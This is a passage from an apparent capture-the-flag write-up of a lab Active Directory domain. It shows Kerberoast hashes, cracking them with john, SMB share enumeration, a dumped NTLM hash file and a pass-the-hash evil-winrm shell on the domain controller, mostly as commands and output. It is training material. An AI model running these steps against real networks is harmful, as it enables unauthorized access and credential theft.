$krb5tgs$23$*file_svc$SOUPEDECODE.LOCAL$soupedecode.local/file_svc*$5d6ecb087202dfd390c8b04b2bb371bb$c4fc1f9bade6cc52615a2fb6eb013402726e95f9bdf6e3311e94220d059974930dd5ea6959c1edd66c03b9163c0c3ea66d73c79f66b98bbd1678c44c12764daab94a1daa94cc8c05703f13c0e15299ddef6bbb5d5a6648d3f4362b0ec61c3a644d8ed8b893f0acf07abc97aff65868e2ad0e716d87727257cbaeb5a0d38748d0481d75d00f40ad03ea382f84bf84308a39ae29af38c53799509c6cd41e0861ed8dde03393056bb76454987411ee472cde0dc5ce107d5d9a3a3166996a466e92d77defa329a6d54d6c072307f04115ea7d5984d005f2e83391aa21bd01f3dbd8ac7f9a46b9e468cbc1286d32cc69bcd42341ce4737a0b55a507ec843050a1910aadbfef0a01ff5f53d0ada59bdd59ab621b52d6bd8ba4d25f7e0c44d179ae90bd5d1f9ab3759c6e52347ab5b92e601498078f77a54c8b9502b56dc3dc94238594d0a7805cd1484c927a8cc6ed0830a42fef897387b676874093c277af46d8d8ec8ea5a707da895575f50785ca53569646a422421da3faad4c56fa89e5178e77106aac39303c98226e500f81ca7f5cbedc791c9cba5e95632f86776b49272a2ed44ddddf667c605781f112e7f1279cb9df4c285f99ee90aa7e1634377f3b407ad1df692f39856d791ac9296fc588d68877acf82f1c12fe3f2d724152c0cec8d039552a8a8a2e8505e433e9f41025e79c97b7bcac2776090e3ed7b44140db6d65c07e0fcda2775a475b5e4264f725b5947024d367a7a82a6fd389972e3f45783a6ecfc4edbf1d9cf99531db7eeb2a229a1f9a69dfcde23e49399eae8ec51e51c726995d977562413f03ec2cfd2a5863f6f669174fa23438d8b5cf258802e9ff1c45414301ef60e8a8151d9846b41842161e69edd6c6891133be356ee5d5672354bd3e8d75bafae28078c0135efe3ab5682b7ec13f2de9cdf561de9c625dc079983d18fc4ab36dfcab51ee3d57dadc250c3db59a1dd3a68100b6f3c29dd7befa5d4e01a515a9200f66a99d2f6fc4dfdecec75dc51bf8b42ddecd8715fc313e3f5130b413853bd958cc86bed39fdd0ced52167be03e66618509b737327d5a0c8d6178155b90b1085d99540afee8d6be995e6cfb778e02ff6c31977c7fddcdd7c770de82933fa243d07b7005b12d9d29fa5f80d387ed95c428c056200b29c932dc265e8666ff777ad55b8ec1a6dd6005f5302b7e36846696de4503841befbfac7d33c01a3c66c22e9e04ef85365592c979a12b1466aed28eb63c267fa5bacc1897637359d9dcde680e31debea4376fe976374c528c96ddf8997b8b84e7da50c3f19a3b923cf403025db12f720f3a947041b24df6cdd84f154034d0c463068dad82213eced586c5993b2832c0e7c5d85136621872bb7211a5d3901ab63b81f8e4b5171c1b85246e21f017d5e2af4fea14170d1c2a551317148076ccfd095b41270ed02305f385d09a1bebc81e62bce44d2edd7a8b4f625cc100e03d78c3afdcde3ec0c1b0
$krb5tgs$23$*firewall_svc$SOUPEDECODE.LOCAL$soupedecode.local/firewall_svc*$6269045538554203be998eae19faad19$47a5faea7757f89473dcdc5de49608726e937421999f172011884165dc37cc0d161f5af747be9102b77012908bdd09b8bb6d1c5d4495b09b7d4db892914e5253d4e010171f67c9b5a5d745f38e603ef8f0a414db964b84ad1bc26c773bc0cacf4acbc706f098a780e0fb314b3f9b7461a7d93efc180a31c1f1e550bd98a732c0b48535e0a5b55f9a0031e253bafc65fa963d45412b708de9f4a367f02cf61f0c5bf937d5aa764e2477bc4be4f0307914fac1aa428dbfe386ca8e709307b64445d1470cd8c5f0fdda736faa6b06fd1834c95cc72ab86f49cd5bd8f0d1ba93338c1f1a8ced6b6d2b20f4a1c41ada01da0d7ab6f425922e98c4671bc145863ba35fb55b2baacf7347a38c72df0f132ae4458e8189d0ebe1c3db4218faf8f82edda0ec28badb001237b31e966cf2df291e32940822cb78d1c39c49521a0507f54ee10f838e853117849f115c909db25242eef03e883d06b646d17de1cf603ef66fca57cf9b951fe1bf3041fee3b939f5743737f7622f45629360cfe6405063753ff40df06b91acf2b4d32df6987cf863eafe56719ae7cbb22dfd28002a8dd132a89875e8fc26fbadfb993272e576f2b1f789eeec124ac2f4c43189f3eb9e23eff1a35f82aa6ca4c7c23f6ade19f7c4c3c49b0909a4ff1419a65a2c447fa46f33d1f5da759841e2254ff8e88b20812fbbafbb57fba30af8050abe59e2287e7108d98c7922dd71635259a9a827b84f320b6052e5481d7f1d8c8229197ebd7a2455def4b00747e2724b1deeb088825ef6e4c9f073ed28066674dc8e352a99a59da05e44bb63085110f9f4eca2f900883041d97db094ef8c3b181e978dee2253d4d9d3fc7903b44dc3f726e72d75b8741a6b01e719dfd2b1708dffe4c3ccb5be1393049935e70730320613cce8a16d91855a1d0583dac0094ad258d78274fd9a97acc424c063e62d9afed5c65cc36d95597d651970c11db7978d254ae678ec9bbe43bfdb3e796c13c3f4da96334056b6cdffa65ec19d32e711fcaac0fb1e4655ec8fba49ce89573865d46911e665fabf9f6211506265f414d344a8230dc168d0108d7cb6d336f3b53c8e4e36f0e2d38f66b5ce3c50fa9a69028637fd64f34beff08072d693eaa7e460286041f942a9b953621ef59cb3b02ec469bfa946b9b52c3f64186ca27624b68018f0fc7b95c5eb052387d0ff8aa1382941dd834a2566b230ea25dcf87d3260ea64583d6d2706efdbc8b44a73874d7e3fa2823743f37db03d1f725ef77d16e11632ad84d748abc02993a913ede41acb5a59ba0efccefffc1a3083fef424bcb8cbb0ecf912ca521d2a2125b6887f5e04fb767e0ff97aef56f125ffe49b8b163b4bc8f7440edb38467da7a982eeb82cc42fa99c4893e11cdcb5edd0d5f980c1ff18b95c7757002d0189043d7a7915e3cdedf19cf8cd49514f73d423272824df906cda9148e7890381837b4c815f2aaa4fdef7133b377ce234303fca2b71
$krb5tgs$23$*backup_svc$SOUPEDECODE.LOCAL$soupedecode.local/backup_svc*$894b0ddcb7aeaeda84d2e30b1131c16c$3903ce9af8eed6e1aa84f1297a152bc9d8ee2d0406566b2e5793599d19cacc32d92b41eb121c4bfc7d17f1b5a3ed6758f49e9d16469c067e4fd9ad79bee21fd9c2972ca91c6c767e51526615b600c507f3dcc5352049645d0da518caa38714cccf31dc41d70bed4a5b20392b0a3d759b446e955d57b2aabaca997135a4f96806699b80900316be15b1787ffd8c357a97fd4fa07907cf54bbf885c273d61f760a8639ef29ba6203c16d817a4054a77f1b73afbb1816877ad8a8d37c7caa640811f10a120bcf5e5a2acb6df02227ef6653fd4c73e877ff711558d676eccde0aa2ae8a2db3aa5ca3838c3fc2b9dd9c255300df580dfe79edd3011ee03d193c2ed3da0de0c1564ff5e3d0bbc4f5e35ed9b681b21a1d2a8866f621acf60fb83454eb569070b20165e27333daec52ddbdb1b3327a02e3b45cd09af2caee6532fae3d2a91c50aa8eab57a5debe6c440f0dec9da34a61ba4988c5a0f3766a619aa69067834d2d6d0ebb8cc7bcf2df21ee7ab03bd72d100c1f86a232d6a7ba9c4d3d343db0806efd9b563a54e14eb27fc4d1b7d97d3b78404c6e93f66f916d19ed176cd95b03b6ab1c1e7ede6e748f551104069be88c2b23fe942b30050d5050a79bce667ffeb1fcb56c4e3b0a13b4e28441d9d30ae4e6b5ee9d6710edf3ff443f1a3e220d128a199e5c7e06286fe3f4c228f4661d3c9e49be8956b1ad0efa1a51a3a659e96e00ecb22649e28c3d8a4bd891eafdf22503eda3ac9218b0b605661712f567b40a9fae9f48f25560db4b8d045c67684b0290db0f311f515fe0083fa3039c79b0a0389b1c23cd22c92c0db7b66f9ca4264f4c916cb6fc168e521d9ed20bfa8366e70303443a57675c0b16b0ca3da368d7cfc4330ac1716995d93f8d27772651338f3aa163cd943d13c85577afb45b036a1b630e30029fd7895d4d80b972970928036a3ea64d68fc6489c0e02148d28d1dde626edb66cabf04d70428c4ee959a476eb9f1dbe6a3ac872728119020950080209a0382723d0b43810195c5a2a9def0c914edafc54a3d922eb55fe40b9e64c06cf3d8d1617ac26b57deeaf686a7c112709079dcd89a09ec4e476af2ba8b92dabfe2f405de8cc3a5c38a39d9f6adeda8a630d69b8723998addc3fda4cd2e8429c26b866f41449305e7e0a4fb2ec5e9d7bd0d95b7cefe129bd64e62e0dd2ed111e058b3f3982df89d9d3397b74408bbc387a0022d1e59d4c3a473ac788943b0df2f626012aa25d14f8f578c18563f1fe3ac95930f6dbf5d604b48752ae1a9826f816e5c5730bc0a6222901f193d0a966862ceb4818e0dbee0e74a5b3cdd5d8745cbf3eeaf2c0b42ab55ece98a6861bcb6052eb2cabd51faf79f3a72eca11afe72441d0567924c04bb5e6aaced1416e6e25119b6e6812cc828ed8363786adbe9b3f79000c6a317e9fe42e6c8eb23721a76c667064cd895f54f3f6da867dc030d6a0ea5abfd4235668919a49872bacc24a81
$krb5tgs$23$*web_svc$SOUPEDECODE.LOCAL$soupedecode.local/web_svc*$c0f743ecf63f7ef67fcd68e90f2c59d9$9c2e1465f5c57293cf00277760f83e0f3153219925359921af6bbb94e3c59daa158e5750cb439671e971a9ed848cd8566391fb1d450893183546db1ea8121f8fbe13276ed1fcf692673c7e0295d33d1630e17023e52361f410a2982ec88a556caa9919009cc660e6d45cce2db4305cffe97722261a92b146907b2d601e5fcb4edc7766cc1185e651dbc278f1ab1b8dce1fc24f08aba31df2d2f185f29257d1f704b60b9c80a48ab963d04673ade9672dc8ca61cf7678ac0e54d6d4ff28c6f9f2019de867b96eae078ed0240d21dc66f9ef1923d148753addfec353cb114077c577d3fb740ad8f6329096d7b0e494dd4cef74e942eb7a69cecd2022ee632fd87d529fbf58620cc58d7bc5fbe4eb1944eff2c8ddceddad095900a42b2d386d8c8acbdeea0ce084fcaadadc3cadf8ed9ebb585b86b7c18922954ed6ba603cb3e78a4c233b507d9857a5f5eb2c24c19179e9cda92f371994d2c8c047b52a58d0613e86f94a73ac43dd3aa52eee0e33039c27b8eae9a3814a89a2c15f5465168d1db604799fc27bdb9ec2c48e9677986ae1cdd6909528135f21a0f45451c2fb473301850b594a7ce30844f3a4da88f2f28777c04f56995433922837fb667913e02990185587ae5de404de23871bb7336f9ce1cb76e53e19cce6b1a8d1d699cbc57515280d98fda6c62c8ff34338d0169337e7be0128b200f8b124572abb29d866a738309e8dfe030f7da4d943ce1a2ec8cbb9325569c11909be9667c5ad9df6253d4d4aa855e32daf034f31448b9f52f0ec8737788c4d00564f044f47d65b98026ed1c7e14d6696164533b37bbf362bb8044190d741d0b53638ac24959a94875e693b83cccc9f75c9bfcb26bc262aedee0a4623c9062bcf79afd1eae4eb99e2a6e90d129d076f371b883cc2814e96b7d314b9bcabd74d7deaa556ba7f440ce5e0e6c14cbdfe73de128358b693f77c7b5d35ac7d865002f4fbbd23f2d75e5a36431c87d87636be1afa848b257e98b9f248d0fdf4cd710ac37d79023c4c484a4240e4835c1a4cdc169ccd4909dccca0113bad1d0eaba2c52824a56710ca7b47efbd109b447b878cfc0a62851f65f0de7a23c897f1854119818eff6846d0a0c68f7b6cf7e71965ab574d8eba3dba1be6986d611089fd5b43463dbdb229485f67b4b8040ad9ccce2ca3e9abbd887ca70986a5752eab30b18414f91909fa8af44f5b0ce5527b003661959e1dc305a5f45b6632033c20694ba78de75b519dbd01504ceda382843233cd3e59a6de7728e824fb4d3b300f297b9f002a9b7b34cf0a023a88f11c17a6a3a647586c7416174ce4bf88d0630d34d47c9ea76a4e495cd0e0abc8803c0dd5190535992294f75ee4f67ee35e770e38b0eed692cfbe1e89251aff875e9573f8a28a9c929b4e4558e9cd3362625f9d40fdeae1a7463fbcb1e4a867fd21c15558a7277a1840ebc5c3e9f361da92410a62b70384b8f5c96313c6fa51135c1010
$krb5tgs$23$*monitoring_svc$SOUPEDECODE.LOCAL$soupedecode.local/monitoring_svc*$6357424536f957fbc348b6318d9fc3cb$cb93cee1ec3cd0a8e05cc523419f38f77e9b6fba1f70470b17e60eca3b1f4b95f098e22f55c4929aa5dbc3f9960dcf9c9edea216081ef2ba678cfc15d59dd4af36b07f815030b3c0de9917a7806b86f6a0e786f5c95f77c172ca33822590230785dec28323c6f01e9f22276f0999ee2895ed86b3c47a070f7c99f3d5f896afe2e8b089efe6c7b8c6c41d4853305798a8fdbebf659c857a69fb2315fac771f9f0cc0d2bf93b57dcb71888d2a2aa204a8ba72eec5ce58251e848fb7de57cbfe7ef5987d95c91cb94a0eea8ef4885dc2deb1c12e44d65c97c156df4b8e4611133d0e7039e2ab0338241a31284d1a7b2f84a769de03aca3f2e75d8d6aa79c7c7a4dad97482c046ec3e63ae69665dbb375fe1abe3be10e83658f640192efe4d14450821eaeabd955877baaa17ab5ffe271fe87a8c65b870f58bf93a160da71a30e6d15d3fa32915db99234674f7c952564e5e087f248ef1646ffcdebf6d8b84e27c42ed491b8a430d3dd391536fef9b96ad2ca4d8220cd4c94a98ddfe7813b669a6290d8d3c7d39f06c5c03a6299a94e73c868e02b287c9dd0ea2f40d8e0271e876b5bb61cfaf8935389c4b95df77ec82982bc8b726e3c3fde23aa2d67b31bada1c18afd0932875dc97c7e7d029883a0baf61b58e8a2301f14b01a3322d40a0227835c05e0a1cf12f8be0f91d615e16dccc5da5e1a65bebb872fe4aa13b7cfcd7c843568c2c6f6e4928543f11ba674f7f858ac0413760e0e0fd71a126621d25cd9b122ea00f8d6a047b85f5c1556cc165f52ced5792b44e2fca38e7cb8ea2de0c43fac8eab25bf90217c318c30a315b42d05fbb82801c6a8593321d5477bb4d3801443d282de12971397b20b9da927571dc4af790649dd9a24e12101c4e18785e6e67a788ae73786416f1acb0c32cf9a0e5327f2f038e4733a4cf9f7f936eb775a7437792ec9dc8bdff530fcad7586bbc9400e6255378c053c7e4554406c7d5ccc056cddda4fa533876c414032c079c85411ba8b8040fbc26e75cf069100044a62d6f56702d60f8a3fade20d32602b6d1fd2582c56386ee9130d9ca24694840c6761bde1c833871a3002b5cb87e119e025ee4e46894d97c71cfa7233045f2e55be15cdf77c35ae21f8398fef940d30afe5b4dd7eca0885b4a1eb850c3be53227838becbd83917922f0d8f7db12af97097b073b9021ddfa76bf0eaf7df0b78df8af8811fed58a5801ebdc564fdd6e28fe8dc76a8a46aa9aa3822302f0bdfcb1f42fcde1a580e279a2128223046e276b9dbf824d72282f66bce601879b4f6b7c43ec87a8bf8787d8ac20a19985eaf3c17242af0ac96c961f3772e8ffaf040c2aef713fa5f108d03f3f39b9dd82e242b0ca6fd6f262e8cb2f6795e6772c80b41ce0e789e5896236412c066883a0f05d675407dc429443489ff6189fb6328145b36205bf5d40090d3911093e00566a8ced193468f01105aed6d6f6d031586758829986b0c5b

```

## Crack the hash

```txt
┌──(kali㉿kali)-[~/thm/soupedecode]
└─$ john -wordlist=/usr/share/wordlists/rockyou.txt hash.txt
Using default input encoding: UTF-8
Loaded 5 password hashes with 5 different salts (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
Password123!!    (?)     
1g 0:00:00:29 DONE (2025-10-26 16:13) 0.03438g/s 493251p/s 2342Kc/s 2342KC/s !!12Honey..*7¡Vamos!
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

we got a password as Password123!!

### Account as file\_svc

```txt
┌──(kali㉿kali)-[~/thm/soupedecode]
└─$ nxc smb soupedecode.local -u 'file_svc' -p 'Password123!!'
SMB         10.201.15.38    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False) 
SMB         10.201.15.38    445    DC01             [+] SOUPEDECODE.LOCAL\file_svc:Password123!! 
                                                                                                     
```

### SMB New Share Access Backup

```txt
┌──(kali㉿kali)-[~/thm/soupedecode]
└─$ nxc smb soupedecode.local -u 'file_svc' -p 'Password123!!' --shares
SMB         10.201.15.38    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False) 
SMB         10.201.15.38    445    DC01             [+] SOUPEDECODE.LOCAL\file_svc:Password123!! 
SMB         10.201.15.38    445    DC01             [*] Enumerated shares
SMB         10.201.15.38    445    DC01             Share           Permissions     Remark
SMB         10.201.15.38    445    DC01             -----           -----------     ------
SMB         10.201.15.38    445    DC01             ADMIN$                          Remote Admin
SMB         10.201.15.38    445    DC01             backup          READ            
SMB         10.201.15.38    445    DC01             C$                              Default share
SMB         10.201.15.38    445    DC01             IPC$            READ            Remote IPC
SMB         10.201.15.38    445    DC01             NETLOGON        READ            Logon server share 
SMB         10.201.15.38    445    DC01             SYSVOL          READ            Logon server share 
SMB         10.201.15.38    445    DC01             Users        
```

```txt
┌──(kali㉿kali)-[~/thm/soupedecode]
└─$ impacket-smbclient soupedecode.local/'file_svc':'Password123!!'@10.201.15.38
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# use backup
# ls
drw-rw-rw-          0  Mon Jun 17 13:41:17 2024 .
drw-rw-rw-          0  Fri Jul 25 13:51:20 2025 ..
-rw-rw-rw-        892  Mon Jun 17 13:41:23 2024 backup_extract.txt
# get backup_extract.txt
# exit

```

### Backup\_extract.txt

```txt
┌──(kali㉿kali)-[~/thm/soupedecode]
└─$ cat backup_extract.txt                     
WebServer$:2119:aad3b435b51404eeaad3b435b51404ee:c47b45f5d4df5a494bd19f13e14f7902:::
DatabaseServer$:2120:aad3b435b51404eeaad3b435b51404ee:406b424c7b483a42458bf6f545c936f7:::
CitrixServer$:2122:aad3b435b51404eeaad3b435b51404ee:48fc7eca9af236d7849273990f6c5117:::
FileServer$:2065:aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559:::
MailServer$:2124:aad3b435b51404eeaad3b435b51404ee:46a4655f18def136b3bfab7b0b4e70e3:::
BackupServer$:2125:aad3b435b51404eeaad3b435b51404ee:46a4655f18def136b3bfab7b0b4e70e3:::
ApplicationServer$:2126:aad3b435b51404eeaad3b435b51404ee:8cd90ac6cba6dde9d8038b068c17e9f5:::
PrintServer$:2127:aad3b435b51404eeaad3b435b51404ee:b8a38c432ac59ed00b2a373f4f050d28:::
ProxyServer$:2128:aad3b435b51404eeaad3b435b51404ee:4e3f0bb3e5b6e3e662611b1a87988881:::
MonitoringServer$:2129:aad3b435b51404eeaad3b435b51404ee:48fc7eca9af236d7849273990f6c5117:::

```

### Shell as FileServer\$

```txt
┌──(kali㉿kali)-[~/thm/soupedecode]
└─$ evil-winrm -i soupedecode.local -u 'FileServer$' -H e41da7e79a4c76dbd9cf79d1cb325559
                                        
Evil-WinRM shell v3.7
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\FileServer$\Documents> 
```

### /priv

```txt
*Evil-WinRM* PS C:\Users\FileServer$\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Enabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Enabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeShutdownPrivilege                       Shut down the system                                               Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Enabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Enabled
SeUndockPrivilege                         Remove computer from docking station                               Enabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Enabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled
```

We have enough right to take control of any file

```txt
*Evil-WinRM* PS C:\Users\FileServer$\Desktop> cd C:\Users
*Evil-WinRM* PS C:\Users> dir


    Directory: C:\Users


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          7/4/2024   3:49 PM                admin
d-----        10/26/2025  11:30 AM                Administrator
d-----        10/26/2025   1:28 PM                FileServer$
d-r---         6/15/2024  10:54 AM                Public
d-----         6/17/2024  10:24 AM                ybob317


*Evil-WinRM* PS C:\Users> cd Administrator
*Evil-WinRM* PS C:\Users\Administrator> dir


    Directory: C:\Users\Administrator


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-r---         6/15/2024  10:54 AM                3D Objects
d-r---         6/15/2024  10:54 AM                Contacts
d-r---         7/25/2025  10:51 AM                Desktop
d-r---         6/18/2025   2:38 PM                Documents
d-r---         6/15/2024  10:54 AM                Downloads
d-r---         6/15/2024  10:54 AM                Favorites
d-r---         6/15/2024  10:54 AM                Links
d-r---         6/15/2024  10:54 AM                Music
d-r---         6/15/2024  10:54 AM                Pictures
d-r---         6/15/2024  10:54 AM                Saved Games
d-r---         6/15/2024  10:54 AM                Searches
d-r---         6/15/2024  10:54 AM                Videos


*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         6/17/2024  10:41 AM                backup
-a----         7/25/2025  10:51 AM             33 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt

```

PWNED!!
